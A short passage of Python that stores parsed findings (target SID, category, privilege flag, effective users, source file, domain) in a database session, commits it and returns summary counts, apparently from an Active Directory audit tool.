                target_sid=f.target_sid,
                category=f.category,
                default_privileged=f.default_privileged,
                effective_users="\n".join(f.effective_users) or None,
                source_file=filename,
                domain=result.domain,
            )
        )

    session.commit()
    return len(result.findings), notable, result.domain
